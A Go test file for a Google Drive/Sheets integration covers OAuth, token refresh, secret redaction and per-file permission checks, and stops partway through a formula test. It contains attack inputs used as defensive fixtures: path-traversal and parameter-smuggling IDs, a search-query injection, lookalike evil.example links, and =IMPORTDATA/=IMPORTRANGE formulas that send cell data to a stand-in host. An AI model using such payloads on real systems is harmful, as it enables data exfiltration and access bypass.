package google_test

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"slices"
	"strings"
	"sync"
	"testing"

	"github.com/riggleg/mosso/internal/google"
	"github.com/riggleg/mosso/internal/google/googletest"
	"github.com/riggleg/mosso/internal/integration"
	"github.com/riggleg/mosso/internal/worker"
)

// fakeAuth is the authorization interface for tests: one workspace
// ("ws") with one Google connection, the scopes and the files given.
type fakeAuth struct {
	mu        sync.Mutex
	cred      integration.Credential
	scopes    []string
	resources []integration.Resource
	calls     []integration.Request
}

func (a *fakeAuth) Authorize(_ context.Context, req integration.Request) (*integration.Authorization, error) {
	a.mu.Lock()
	defer a.mu.Unlock()
	a.calls = append(a.calls, req)
	switch {
	case req.Workspace != "ws" || req.Provider != google.ProviderID:
		return nil, fmt.Errorf("%w: google is not enabled for this workspace or its section", integration.ErrDenied)
	case !slices.Contains(a.scopes, req.Scope):
		return nil, fmt.Errorf("%w: this workspace's google access does not include the scope %q", integration.ErrDenied, req.Scope)
	}
	return &integration.Authorization{
		Connection: integration.Connection{ID: 7, Provider: google.ProviderID, Label: googletest.Email, Scopes: []string{google.ScopeRead, google.ScopeWrite}},
		Scopes:     a.scopes, Credential: a.cred, Resources: slices.Clone(a.resources),
	}, nil
}

func (a *fakeAuth) asked() int {
	a.mu.Lock()
	defer a.mu.Unlock()
	n := len(a.calls)
	a.calls = nil
	return n
}

var oauthReq = integration.OAuthRequest{
	State: "state-123", RedirectURI: "http://127.0.0.1:8080/integrations/oauth/callback",
	Challenge: "challenge-abc", Verifier: "verifier-abc", Scopes: []string{google.ScopeRead, google.ScopeWrite},
}

// connect signs in to the fake Google and returns the account.
func connect(t *testing.T, fake *googletest.Fake, p *google.Provider, req integration.OAuthRequest) integration.Account {
	t.Helper()
	u, err := p.AuthURL(req)
	if err != nil {
		t.Fatal(err)
	}
	fake.Consent(t, u)
	acct, err := p.Exchange(context.Background(), req, googletest.Code)
	if err != nil {
		t.Fatal(err)
	}
	return acct
}

// setup returns a fake Google, a provider and its authorizer with the
// account connected: Budget is selected read/write, Roadmap and notes.txt
// read-only and read/write; Salaries and photo.png are selected not at all
// and read-only.
func setup(t *testing.T) (*googletest.Fake, *google.Provider, *fakeAuth) {
	t.Helper()
	fake := googletest.New(t)
	auth := &fakeAuth{scopes: []string{google.ScopeRead, google.ScopeWrite}}
	p := google.New(auth, fake.Config())
	auth.cred = connect(t, fake, p, oauthReq).Credential
	auth.resources = []integration.Resource{
		{ID: "sheet-budget-0001", Name: "Budget", Kind: "spreadsheet", Access: integration.AccessWrite},
		{ID: "doc-roadmap-00001", Name: "Roadmap", Kind: "document", Access: integration.AccessRead},
		{ID: "file-notes-000001", Name: "notes.txt", Kind: "file", Access: integration.AccessWrite},
		{ID: "file-photo-000001", Name: "photo.png", Kind: "file", Access: integration.AccessRead},
	}
	fake.Requests()
	return fake, p, auth
}

// call runs a tool for the workspace "ws" and checks that neither the
// result nor the error contains a token.
func call(t *testing.T, fake *googletest.Fake, p *google.Provider, tool, args string) (map[string]any, error) {
	t.Helper()
	res, err := p.CallTool(context.Background(), "ws", tool, []byte(args))
	raw, _ := json.Marshal(res)
	text := string(raw)
	if err != nil {
		text += err.Error()
	}
	for _, tok := range append(fake.Tokens(), googletest.ClientSecret) {
		if strings.Contains(text, tok) {
			t.Fatalf("%s %s: the answer contains a credential: %s", tool, args, text)
		}
	}
	if err != nil {
		return nil, err
	}
	var out map[string]any
	if err := json.Unmarshal(raw, &out); err != nil {
		t.Fatal(err)
	}
	return out, nil
}

func mustCall(t *testing.T, fake *googletest.Fake, p *google.Provider, tool, args string) map[string]any {
	t.Helper()
	out, err := call(t, fake, p, tool, args)
	if err != nil {
		t.Fatalf("%s %s: %v", tool, args, err)
	}
	return out
}

// wantRefused checks that a call is refused for the reason, as a denial,
// and that Google was asked nothing.
func wantRefused(t *testing.T, fake *googletest.Fake, p *google.Provider, tool, args, why string) {
	t.Helper()
	fake.Requests()
	_, err := call(t, fake, p, tool, args)
	if err == nil || !strings.Contains(err.Error(), why) {
		t.Fatalf("%s %s: err = %v; want one about %q", tool, args, err, why)
	}
	if reqs := fake.Requests(); len(reqs) != 0 {
		t.Fatalf("%s %s was refused, but Google was asked: %v", tool, args, reqs)
	}
}

func TestInfoAndUnconfigured(t *testing.T) {
	p := google.New(&fakeAuth{}, google.Config{})
	info := p.Info()
	if !info.OAuth || !info.Resources || info.Unavailable == "" || !strings.Contains(info.Unavailable, google.EnvClientID) {
		t.Fatalf("info = %+v", info)
	}
	if _, err := p.AuthURL(oauthReq); err == nil {
		t.Fatal("a consent URL without an OAuth client")
	}
	if _, err := p.Connect(context.Background(), integration.ConnectRequest{}); err == nil {
		t.Fatal("Connect must refuse: Google is connected with OAuth")
	}
	var reg integration.Registry
	if err := reg.Register(p); err != nil {
		t.Fatal(err)
	}
	if p := google.New(&fakeAuth{}, googletest.New(t).Config()); p.Info().Unavailable != "" {
		t.Fatalf("configured, but unavailable: %s", p.Info().Unavailable)
	}
	// Every tool the provider runs is one the worker lists, and the other
	// way round.
	var listed []string
	for _, tool := range worker.Tools {
		if strings.HasPrefix(tool.Name, "google_") {
			listed = append(listed, tool.Name)
		}
	}
	if got := p.Tools(); !slices.Equal(got, listed) {
		t.Fatalf("tools = %v; the worker lists %v", got, listed)
	}
}

// TestOAuthClientFromSettings: a client entered in Settings is used for
// sign-ins and token renewals from the next request on, unless the
// environment configures one, which takes precedence.
func TestOAuthClientFromSettings(t *testing.T) {
	fake := googletest.New(t)
	cfg := fake.Config()
	cfg.ClientID, cfg.ClientSecret = "", ""
	auth := &fakeAuth{scopes: []string{google.ScopeRead}}
	p := google.New(auth, cfg)
	if c := p.Info().OAuthClient; c == nil || c.Source != "" || c.SecretSet || c.EnvClientSecret != google.EnvClientSecret {
		t.Fatalf("without a client: %+v", c)
	}

	client := integration.OAuthClient{ID: googletest.ClientID, Secret: googletest.ClientSecret}
	for _, bad := range []integration.OAuthClient{
		{},
		{ID: googletest.ClientID},
		{Secret: googletest.ClientSecret},
		{ID: "123-abc", Secret: googletest.ClientSecret},
		{ID: googletest.ClientSecret, Secret: googletest.ClientSecret},
		{ID: "a b" + ".apps.googleusercontent.com", Secret: googletest.ClientSecret},
		{ID: googletest.ClientID, Secret: "with space"},
		{ID: googletest.ClientID, Secret: "tab\there"},
	} {
		err := p.CheckOAuthClient(bad)
		if err == nil {
			t.Fatalf("CheckOAuthClient(%q) accepted it", bad.ID)
		}
		if strings.Contains(err.Error(), googletest.ClientSecret) {
			t.Fatalf("CheckOAuthClient: the error repeats the secret: %v", err)
		}
	}
	if err := p.CheckOAuthClient(client); err != nil {
		t.Fatal(err)
	}
	p.SetOAuthClient(client)
	info := p.Info()
	if info.Unavailable != "" || info.OAuthClient.Source != integration.OAuthClientFromSettings || info.OAuthClient.ClientID != googletest.ClientID || !info.OAuthClient.SecretSet {
		t.Fatalf("with a client from Settings: %+v %+v", info, info.OAuthClient)
	}
	if raw, _ := json.Marshal(info); strings.Contains(string(raw), googletest.ClientSecret) {
		t.Fatalf("Info has the secret: %s", raw)
	}
	auth.cred = connect(t, fake, p, oauthReq).Credential
	auth.resources = []integration.Resource{{ID: "sheet-budget-0001", Name: "Budget", Kind: "spreadsheet", Access: integration.AccessRead}}

	// Without a client nothing is signed in to, or renewed.
	p.SetOAuthClient(integration.OAuthClient{})
	if _, err := p.AuthURL(oauthReq); err == nil {
		t.Fatal("a consent URL after the client was removed")
	}
	fake.ExpireAccessTokens()
	if _, err := call(t, fake, p, "google_sheets_get", `{"spreadsheet_id":"sheet-budget-0001"}`); err == nil || !strings.Contains(err.Error(), "not set up") {
		t.Fatalf("a call without a client: %v", err)
	}
	p.SetOAuthClient(client)
	mustCall(t, fake, p, "google_sheets_get", `{"spreadsheet_id":"sheet-budget-0001"}`)

	// The environment's client wins, and cannot be changed in Settings.
	env := google.New(auth, fake.Config())
	if err := env.CheckOAuthClient(client); err == nil || !strings.Contains(err.Error(), google.EnvClientID) {
		t.Fatalf("CheckOAuthClient with the environment: %v", err)
	}
	env.SetOAuthClient(integration.OAuthClient{ID: "other.apps.googleusercontent.com", Secret: "other"})
	if c := env.Info().OAuthClient; c.Source != integration.OAuthClientFromEnv || c.ClientID != googletest.ClientID {
		t.Fatalf("with the environment: %+v", c)
	}
	// Half a client in the environment is not completed from Settings.
	halfCfg := fake.Config()
	halfCfg.ClientSecret = ""
	half := google.New(auth, halfCfg)
	half.SetOAuthClient(client)
	if msg := half.Info().Unavailable; !strings.Contains(msg, google.EnvClientSecret) {
		t.Fatalf("half a client in the environment: %q", msg)
	}
}

func TestConnect(t *testing.T) {
	fake := googletest.New(t)
	p := google.New(&fakeAuth{}, fake.Config())

	// Reading only asks Google for read-only access.
	readOnly := oauthReq
	readOnly.Scopes = []string{google.ScopeRead}
	u, _ := p.AuthURL(readOnly)
	q := fake.Consent(t, u)
	for key, want := range map[string]string{
		"client_id": googletest.ClientID, "redirect_uri": readOnly.RedirectURI, "response_type": "code", "state": "state-123",
		"scope": "https://www.googleapis.com/auth/drive.readonly", "access_type": "offline", "prompt": "consent",
		"code_challenge": "challenge-abc", "code_challenge_method": "S256",
	} {
		if q.Get(key) != want {
			t.Errorf("consent URL: %s = %q, want %q", key, q.Get(key), want)
		}
	}
	if strings.Contains(u, googletest.ClientSecret) || strings.Contains(u, readOnly.Verifier) {
		t.Fatalf("the consent URL contains a secret: %s", u)
	}
	acct, err := p.Exchange(context.Background(), readOnly, googletest.Code)
	if err != nil {
		t.Fatal(err)
	}
	if acct.Label != googletest.Email || !slices.Equal(acct.Scopes, []string{google.ScopeRead}) {
		t.Fatalf("account = %q %v", acct.Label, acct.Scopes)
	}
	if !strings.Contains(acct.Credential.Reveal(), "refresh-token") || strings.Contains(acct.Credential.Reveal(), "access-token") {
		t.Fatal("the credential to store must be the refresh token, not an access token")
	}

	// Writing asks for more; the account gets what Google really granted.
	acct = connect(t, fake, p, oauthReq)
	if !slices.Equal(acct.Scopes, []string{google.ScopeRead, google.ScopeWrite}) {
		t.Fatalf("scopes = %v", acct.Scopes)
	}
	fake.Granted = "https://www.googleapis.com/auth/drive.readonly"
	if acct = connect(t, fake, p, oauthReq); !slices.Equal(acct.Scopes, []string{google.ScopeRead}) {
		t.Fatalf("scopes when only reading was granted = %v", acct.Scopes)
	}
	// A sign-in that fails must not cost the account the connection it
	// already has: nothing is revoked with Google.
	valid := len(fake.Tokens())
	fake.Granted = "openid"
	if _, err := p.Exchange(context.Background(), oauthReq, googletest.Code); err == nil || !strings.Contains(err.Error(), "not granted") {
		t.Fatalf("without Drive access: %v", err)
	}
	if n := len(fake.Tokens()); n < valid {
		t.Fatalf("a refused sign-in revoked tokens with Google: %d were valid, %d are", valid, n)
	}
	fake.Granted = ""

	// Failures say nothing secret.
	fake.NoRefreshToken = true
	if _, err := p.Exchange(context.Background(), oauthReq, googletest.Code); err == nil || !strings.Contains(err.Error(), "refresh token") {
		t.Fatalf("without a refresh token: %v", err)
	}
	fake.NoRefreshToken = false
	_, err = p.Exchange(context.Background(), oauthReq, "wrong-code-999")
	if err == nil || strings.Contains(err.Error(), "wrong-code-999") || strings.Contains(err.Error(), googletest.ClientSecret) || strings.Contains(err.Error(), oauthReq.Verifier) {
		t.Fatalf("a wrong code: %v", err)
	}
	cfg := fake.Config()
	cfg.ClientSecret = "wrong-xxxxxxxxxxxx"
	_, err = google.New(&fakeAuth{}, cfg).Exchange(context.Background(), oauthReq, googletest.Code)
	if err == nil || !strings.Contains(err.Error(), "invalid_client") || strings.Contains(err.Error(), "wrong-xxxxxxxxxxxx") {
		t.Fatalf("a wrong client secret: %v", err)
	}
}

// TestTokenRefresh: access tokens are made from the refresh token when
// needed, reused while they are valid, and remade when Google refuses one.
func TestTokenRefresh(t *testing.T) {
	fake, first, auth := setup(t)
	// A Mosso that restarted has only what is stored: the refresh token.
	p := google.New(auth, fake.Config())
	args := `{"file_id":"file-notes-000001"}`
	mustCall(t, fake, p, worker.ToolGoogleGetFile, args)
	mustCall(t, fake, p, worker.ToolGoogleGetFile, args)
	if n := fake.Refreshes(); n != 1 {
		t.Fatalf("%d refreshes for two calls, want 1", n)
	}
	// The token expires early, or Google drops it: one more refresh, and
	// the call succeeds all the same.
	fake.ExpireAccessTokens()
	mustCall(t, fake, p, worker.ToolGoogleGetFile, args)
	if n := fake.Refreshes(); n != 2 {
		t.Fatalf("%d refreshes after the access token was refused, want 2", n)
	}
	// A token about to expire is not used.
	fake.ExpiresIn = 30
	fake.ExpireAccessTokens()
	mustCall(t, fake, p, worker.ToolGoogleGetFile, args)
	mustCall(t, fake, p, worker.ToolGoogleGetFile, args)
	if n := fake.Refreshes(); n != 4 {
		t.Fatalf("%d refreshes with short-lived tokens, want 4", n)
	}
	// Calls that arrive together share one refresh.
	fake.ExpiresIn = 3600
	p = google.New(auth, fake.Config())
	var wg sync.WaitGroup
	for range 8 {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if _, err := p.CallTool(context.Background(), "ws", worker.ToolGoogleGetFile, []byte(args)); err != nil {
				t.Error(err)
			}
		}()
	}
	wg.Wait()
	if n := fake.Refreshes(); n != 5 {
		t.Fatalf("%d refreshes after 8 concurrent calls, want 5", n)
	}

	// The user removed Mosso's access in their Google account.
	fake.RevokeAll()
	for _, prov := range []*google.Provider{first, p} {
		_, err := call(t, fake, prov, worker.ToolGoogleGetFile, args)
		if err == nil || !strings.Contains(err.Error(), "sign in to the Google account again") || strings.Contains(err.Error(), "refresh-token") {
			t.Fatalf("after the access was removed: %v", err)
		}
	}
	// A credential that is not ours is refused without asking Google.
	auth.cred = "garbage"
	wantRefused(t, fake, p, worker.ToolGoogleGetFile, args, "cannot be read")
}

func TestRevoke(t *testing.T) {
	fake, p, auth := setup(t)
	if err := p.Revoke(context.Background(), auth.cred); err != nil {
		t.Fatal(err)
	}
	if n := len(fake.Tokens()); n != 0 {
		t.Fatalf("%d tokens are still valid after Revoke", n)
	}
	if _, err := call(t, fake, p, worker.ToolGoogleGetFile, `{"file_id":"file-notes-000001"}`); err == nil {
		t.Fatal("a revoked account was used")
	}
	if err := p.Revoke(context.Background(), auth.cred); err == nil || strings.Contains(err.Error(), "refresh-token") {
		t.Fatalf("revoking twice: %v", err)
	}
}

// TestOnlySelectedFiles is the resource-level permission check: whatever
// the agent names, only the files the user selected are reached, and only
// those marked read/write are changed.
func TestOnlySelectedFiles(t *testing.T) {
	fake, p, auth := setup(t)
	const notSelected = "that the user allowed this workspace"

	// Salaries is in the account, but not selected.
	for tool, args := range map[string]string{
		worker.ToolGoogleGetFile:      `{"file_id":"file-secret-00001"}`,
		worker.ToolGoogleReadFile:     `{"file_id":"file-secret-00001"}`,
		worker.ToolGoogleUpdateFile:   `{"file_id":"file-secret-00001","content":"x"}`,
		worker.ToolGoogleSheetsGet:    `{"spreadsheet_id":"file-secret-00001"}`,
		worker.ToolGoogleSheetsRead:   `{"spreadsheet_id":"file-secret-00001","range":"A1:B2"}`,
		worker.ToolGoogleSheetsUpdate: `{"spreadsheet_id":"file-secret-00001","range":"A1","values":[["x"]]}`,
		worker.ToolGoogleSheetsAppend: `{"spreadsheet_id":"file-secret-00001","range":"A1","values":[["x"]]}`,
	} {
		wantRefused(t, fake, p, tool, args, notSelected)
	}
	if got := fake.File("file-secret-00001").Cells[0][1]; got != "1000000" {
		t.Fatalf("an unselected spreadsheet was changed: %v", got)
	}

	// Things that are not file IDs never reach the authorizer or Google.
	auth.asked()
	for _, id := range []string{"", "..", "sheet-budget-0001/../file-secret-00001", "file-secret-00001?x=1", "a b", "sheet-budget-0001%2F..", strings.Repeat("a", 300)} {
		args, _ := json.Marshal(map[string]any{"file_id": id})
		wantRefused(t, fake, p, worker.ToolGoogleReadFile, string(args), "not a Google Drive file ID")
		args, _ = json.Marshal(map[string]any{"spreadsheet_id": id, "range": "A1"})
		wantRefused(t, fake, p, worker.ToolGoogleSheetsRead, string(args), "not a Google Drive file ID")
	}
	if n := auth.asked(); n != 0 {
		t.Fatalf("the authorizer was asked %d times about invalid IDs", n)
	}

	// Read-only files are read, not written.
	if out := mustCall(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"doc-roadmap-00001"}`); out["content"] != "# Roadmap\n\nShip it.\n" || out["content_type"] != "text/markdown" {
		t.Fatalf("read a document: %v", out)
	}
	wantRefused(t, fake, p, worker.ToolGoogleUpdateFile, `{"file_id":"doc-roadmap-00001","content":"gone"}`, "read-only for this workspace")
	auth.resources[0].Access = integration.AccessRead // Budget
	wantRefused(t, fake, p, worker.ToolGoogleSheetsUpdate, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","values":[["x"]]}`, "read-only for this workspace")
	wantRefused(t, fake, p, worker.ToolGoogleSheetsAppend, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","values":[["x"]]}`, "read-only for this workspace")
	if out := mustCall(t, fake, p, worker.ToolGoogleSheetsRead, `{"spreadsheet_id":"sheet-budget-0001","range":"Sheet1!A1:B2"}`); out["rows"] != float64(2) {
		t.Fatalf("read a read-only spreadsheet: %v", out)
	}
	auth.resources[0].Access = integration.AccessWrite

	// A workspace that was only given reading cannot write a read/write
	// file; one that was given neither can do nothing.
	auth.scopes = []string{google.ScopeRead}
	wantRefused(t, fake, p, worker.ToolGoogleSheetsUpdate, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","values":[["x"]]}`, `does not include the scope "files:write"`)
	wantRefused(t, fake, p, worker.ToolGoogleUpdateFile, `{"file_id":"file-notes-000001","content":"x"}`, `does not include the scope "files:write"`)
	list := mustCall(t, fake, p, worker.ToolGoogleListFiles, `{}`)
	for _, f := range list["files"].([]any) {
		if got := fmt.Sprint(f.(map[string]any)["access"]); got != "[read]" {
			t.Fatalf("a read-only workspace lists %v", f)
		}
	}
	auth.scopes = nil
	for _, tool := range p.Tools() {
		wantRefused(t, fake, p, tool, `{"file_id":"file-notes-000001","spreadsheet_id":"sheet-budget-0001","range":"A1","values":[["x"]],"content":"x"}`, "Only the user can change this")
	}
	auth.scopes = []string{google.ScopeRead, google.ScopeWrite}

	// Another workspace has nothing, whatever it asks for.
	if _, err := p.CallTool(context.Background(), "other", worker.ToolGoogleReadFile, []byte(`{"file_id":"file-notes-000001"}`)); !errors.Is(err, integration.ErrDenied) {
		t.Fatalf("another workspace: %v", err)
	}

	// Unselecting a file applies to the next call.
	mustCall(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001"}`)
	saved := auth.resources
	auth.resources = auth.resources[:2]
	wantRefused(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001"}`, notSelected)
	auth.resources = saved

	// A range cannot lead out of the selected spreadsheet, or add
	// parameters to the request.
	fake.Requests()
	for _, rng := range []string{"../../file-secret-00001/values/A1", "A1?valueInputOption=USER_ENTERED&x=", "A1/../../../file-secret-00001", "A1#"} {
		args, _ := json.Marshal(map[string]any{"spreadsheet_id": "sheet-budget-0001", "range": rng, "values": [][]any{{"x"}}})
		_, _ = call(t, fake, p, worker.ToolGoogleSheetsUpdate, string(args))
		_, _ = call(t, fake, p, worker.ToolGoogleSheetsRead, strings.Replace(string(args), `"values":[["x"]]`, `"render":"formula"`, 1))
	}
	for _, req := range fake.Requests() {
		_, uri, _ := strings.Cut(req, " ")
		path, query, _ := strings.Cut(uri, "?")
		if !strings.HasPrefix(path, "/sheets/v4/spreadsheets/sheet-budget-0001/values/") || strings.Contains(path, "/..") || strings.Count(query, "=") != 1 || strings.Contains(query, "USER_ENTERED") {
			t.Fatalf("a range changed the request: %s", req)
		}
	}
	if got := fake.File("file-secret-00001").Cells[0][1]; got != "1000000" {
		t.Fatalf("an unselected spreadsheet was changed: %v", got)
	}

	// Arguments are checked strictly.
	wantRefused(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001","workspace":"other"}`, "invalid arguments")
	wantRefused(t, fake, p, worker.ToolGoogleSheetsRead, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","render":"html"}`, "render must be")
	wantRefused(t, fake, p, worker.ToolGoogleSheetsUpdate, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","values":[[{"formula":"x"}]]}`, "values must be")
	wantRefused(t, fake, p, worker.ToolGoogleSheetsUpdate, `{"spreadsheet_id":"sheet-budget-0001","range":"A1","values":[]}`, "values is empty")
	wantRefused(t, fake, p, worker.ToolGoogleSheetsUpdate, `{"spreadsheet_id":"sheet-budget-0001","range":"","values":[["x"]]}`, "A1 notation")
	wantRefused(t, fake, p, "google_drive_delete_file", `{"file_id":"file-notes-000001"}`, "unknown tool")
}

func TestDriveTools(t *testing.T) {
	fake, p, _ := setup(t)

	list := mustCall(t, fake, p, worker.ToolGoogleListFiles, ``)
	files := list["files"].([]any)
	if len(files) != 4 || list["connection"].(map[string]any)["account"] != googletest.Email {
		t.Fatalf("list = %v", list)
	}
	byID := map[string]string{}
	for _, f := range files {
		m := f.(map[string]any)
		byID[m["id"].(string)] = fmt.Sprint(m["access"])
	}
	if byID["sheet-budget-0001"] != "[read write]" || byID["doc-roadmap-00001"] != "[read]" || byID["file-secret-00001"] != "" {
		t.Fatalf("list = %v", byID)
	}
	if reqs := fake.Requests(); len(reqs) != 0 {
		t.Fatalf("listing the selection asked Google: %v", reqs)
	}

	meta := mustCall(t, fake, p, worker.ToolGoogleGetFile, `{"file_id":"file-notes-000001"}`)
	if meta["name"] != "notes.txt" || meta["mime_type"] != "text/plain" || meta["access"] != "write" {
		t.Fatalf("metadata = %v", meta)
	}
	if out := mustCall(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001"}`); out["content"] != "remember the milk\n" || out["next_offset"] != nil {
		t.Fatalf("read a text file: %v", out)
	}
	if out := mustCall(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"sheet-budget-0001"}`); out["content"] != "Item,Cost\nRent,1200\n" || out["content_type"] != "text/csv" {
		t.Fatalf("read a spreadsheet as CSV: %v", out)
	}
	if _, err := call(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-photo-000001"}`); err == nil || !strings.Contains(err.Error(), "not text") {
		t.Fatalf("read an image: %v", err)
	}

	// Long files come in parts that fit an answer, whatever they contain.
	long := strings.Repeat("<&> héllo wörld \"quoted\"\n", 12000) // ~300 KB; < > & grow sixfold in JSON
	fake.Files["file-notes-000001"].Content = long
	var got strings.Builder
	offset, parts := 0, 0
	for {
		out := mustCall(t, fake, p, worker.ToolGoogleReadFile, fmt.Sprintf(`{"file_id":"file-notes-000001","offset":%d}`, offset))
		if raw, _ := json.Marshal(out); len(raw) > 100<<10 {
			t.Fatalf("a part takes %d bytes, more than an answer carries", len(raw))
		}
		got.WriteString(out["content"].(string))
		parts++
		next, more := out["next_offset"].(float64)
		if !more {
			break
		}
		if int(next) <= offset {
			t.Fatalf("next_offset %v does not advance from %d", next, offset)
		}
		offset = int(next)
	}
	if got.String() != long || parts < 4 {
		t.Fatalf("%d parts, %d of %d bytes", parts, got.Len(), len(long))
	}
	if out := mustCall(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001","offset":99999999}`); out["content"] != "" {
		t.Fatalf("past the end: %v", out["content"])
	}

	// Writing replaces a plain file's content, and nothing else.
	out := mustCall(t, fake, p, worker.ToolGoogleUpdateFile, `{"file_id":"file-notes-000001","content":"buy oat milk\n"}`)
	if f := fake.File("file-notes-000001"); f.Content != "buy oat milk\n" || f.MimeType != "text/plain" || out["bytes"] != float64(13) {
		t.Fatalf("after the update: %+v, %v", f, out)
	}
	if _, err := call(t, fake, p, worker.ToolGoogleUpdateFile, `{"file_id":"sheet-budget-0001","content":"a,b"}`); err == nil || !strings.Contains(err.Error(), worker.ToolGoogleSheetsUpdate) {
		t.Fatalf("replacing a spreadsheet's content: %v", err)
	}
	if _, err := call(t, fake, p, worker.ToolGoogleUpdateFile, `{"file_id":"file-notes-000001"}`); err == nil || !strings.Contains(err.Error(), "content is required") {
		t.Fatalf("without content: %v", err)
	}
	// A file deleted in Google since it was selected.
	delete(fake.Files, "file-notes-000001")
	if _, err := call(t, fake, p, worker.ToolGoogleReadFile, `{"file_id":"file-notes-000001"}`); err == nil || !strings.Contains(err.Error(), "cannot find that file") {
		t.Fatalf("a deleted file: %v", err)
	}
}

func TestSheetsTools(t *testing.T) {
	fake, p, _ := setup(t)
	const id = `"spreadsheet_id":"sheet-budget-0001"`

	doc := mustCall(t, fake, p, worker.ToolGoogleSheetsGet, `{`+id+`}`)
	sheet := doc["sheets"].([]any)[0].(map[string]any)
	if doc["title"] != "Budget" || sheet["title"] != "Sheet1" || sheet["rows"] != float64(1000) {
		t.Fatalf("spreadsheet = %v", doc)
	}
	got := mustCall(t, fake, p, worker.ToolGoogleSheetsRead, `{`+id+`,"range":"Sheet1!A1:B2"}`)
	if fmt.Sprint(got["values"]) != "[[Item Cost] [Rent 1200]]" {
		t.Fatalf("values = %v", got["values"])
	}
	if reqs := fake.Requests(); !strings.Contains(reqs[len(reqs)-1], "/values/Sheet1%21A1:B2?valueRenderOption=FORMATTED_VALUE") {
		t.Fatalf("request = %v", reqs)
	}

	// Values are stored as given.
	up := mustCall(t, fake, p, worker.ToolGoogleSheetsUpdate, `{`+id+`,"range":"Sheet1!A1","values":[["Item","Cost"],["Rent",1250.5],["Paid",true],["=SUM(B2)",null]]}`)
	if up["updated_rows"] != float64(4) || up["updated_cells"] != float64(8) {
		t.Fatalf("update = %v", up)
	}
	if reqs := fake.Requests(); !strings.HasSuffix(reqs[len(reqs)-1], "valueInputOption=RAW") {
		t.Fatalf("request = %v", reqs)
	}
	if cells := fake.File("sheet-budget-0001").Cells; fmt.Sprint(cells) != "[[Item Cost] [Rent 1250.5] [Paid true] [=SUM(B2) <nil>]]" {
		t.Fatalf("cells = %v", cells)
	}
	mustCall(t, fake, p, worker.ToolGoogleSheetsAppend, `{`+id+`,"range":"Sheet1","values":[["Total","=SUM(B2:B3)"]]}`)
	if reqs := fake.Requests(); !strings.Contains(reqs[len(reqs)-1], "/values/Sheet1:append?") || !strings.HasSuffix(reqs[len(reqs)-1], "valueInputOption=RAW") {
		t.Fatalf("request = %v", reqs)
	}
	if cells := fake.File("sheet-budget-0001").Cells; len(cells) != 5 || cells[4][0] != "Total" {
		t.Fatalf("cells after the append = %v", cells)
	}

	// The Sheets tools on a file that is not a spreadsheet say so.
	if _, err := call(t, fake, p, worker.ToolGoogleSheetsRead, `{"spreadsheet_id":"file-notes-000001","range":"A1"}`); err == nil || !strings.Contains(err.Error(), "is not a Google spreadsheet") {
		t.Fatalf("a text file as a spreadsheet: %v", err)
	}
}

func TestSelectingFiles(t *testing.T) {
	fake, p, auth := setup(t)
	ctx := context.Background()
	for _, ref := range []string{
		"sheet-budget-0001",
		"https://docs.google.com/spreadsheets/d/sheet-budget-0001/edit#gid=0",
		"https://docs.google.com/spreadsheets/d/sheet-budget-0001",
		"https://drive.google.com/file/d/sheet-budget-0001/view?usp=sharing",
		"https://drive.google.com/open?id=sheet-budget-0001",
		"  https://docs.google.com/document/u/0/d/sheet-budget-0001/edit  ",
	} {
		res, err := p.LookupResource(ctx, auth.cred, ref)
		if err != nil || res.ID != "sheet-budget-0001" || res.Name != "Budget" || res.Kind != "spreadsheet" || !strings.HasPrefix(res.URL, "https://") || res.Access != "" {
			t.Fatalf("lookup %q = %+v, %v", ref, res, err)
		}
	}
	fake.Requests()
	for ref, why := range map[string]string{
		"https://evil.example/d/sheet-budget-0001/edit":            "not a Google Drive link",
		"http://docs.google.com/spreadsheets/d/sheet-budget-0001":  "not a Google Drive link",
		"https://docs.google.com.evil.example/d/sheet-budget-0001": "not a Google Drive link",
		"budget": "not a Google Drive link",
		"https://drive.google.com/drive/folders/folder-stuff-0001":     "folder",
		"https://docs.google.com/spreadsheets/d/does-not-exist-1/edit": "cannot find that file",
	} {
		if _, err := p.LookupResource(ctx, auth.cred, ref); err == nil || !strings.Contains(err.Error(), why) {
			t.Fatalf("lookup %q: %v; want one about %q", ref, err, why)
		}
	}
	for _, req := range fake.Requests() {
		if strings.Contains(req, "evil") || strings.Contains(req, "budget") {
			t.Fatalf("a refused reference was looked up: %s", req)
		}
	}
	fake.Files["file-notes-000001"].Trashed = true
	if _, err := p.LookupResource(ctx, auth.cred, "file-notes-000001"); err == nil || !strings.Contains(err.Error(), "trash") {
		t.Fatalf("a trashed file: %v", err)
	}

	found, err := p.SearchResources(ctx, auth.cred, "bud")
	if err != nil || len(found) != 1 || found[0].ID != "sheet-budget-0001" {
		t.Fatalf("search = %+v, %v", found, err)
	}
	// Everything but folders and the trash; quotes do not end the query.
	if found, err = p.SearchResources(ctx, auth.cred, ""); err != nil || len(found) != 4 {
		t.Fatalf("recent files = %+v, %v", found, err)
	}
	if found, err = p.SearchResources(ctx, auth.cred, `x' or name contains 'Sal`); err != nil || len(found) != 0 {
		t.Fatalf("a query with quotes = %+v, %v", found, err)
	}
}

// TestFormulasAreNeverEvaluated: whatever the agent writes, and however it
// asks, Google is told to store the values as they are (RAW), so text that
// looks like a formula stays text. There is no argument that changes it.
func TestFormulasAreNeverEvaluated(t *testing.T) {
	fake, p, _ := setup(t)
	const id = `"spreadsheet_id":"sheet-budget-0001"`
	formulas := []string{`=IMPORTRANGE(\"https://docs.google.com/spreadsheets/d/file-secret-00001\",\"A1:B9\")`, `=IMPORTDATA(\"https://evil.example/?\"&A1)`, `+SUM(A1:A9)`, `-1+1`, `@A1`, `=1+1`}
	rows := `[["` + strings.Join(formulas, `"],["`) + `"]]`
	fake.Requests()
	for _, tool := range []string{worker.ToolGoogleSheetsUpdate, worker.ToolGoogleSheetsAppend} {
		mustCall(t, fake, p, tool, `{`+id+`,"range":"Sheet1!A1","values":`+rows+`}`)
	}
